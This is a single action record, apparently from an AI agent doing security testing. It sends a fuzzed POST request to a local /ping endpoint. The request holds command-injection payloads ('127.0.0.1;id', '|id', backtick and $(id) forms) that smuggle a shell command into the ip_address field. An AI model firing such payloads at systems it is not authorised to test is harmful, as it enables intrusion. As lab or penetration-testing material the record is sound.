# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-body-size":4096,"max-requests":5,"method":"POST","timeout":20,"url":"http://127.0.0.1:32981/ping","variables":{"payload":["127.0.0.1","127.0.0.1;id","127.0.0.1|id","127.0.0.1`id`","127.0.0.1$(id)"]}},"identifier":"ping_baseline_and_injection"}
```

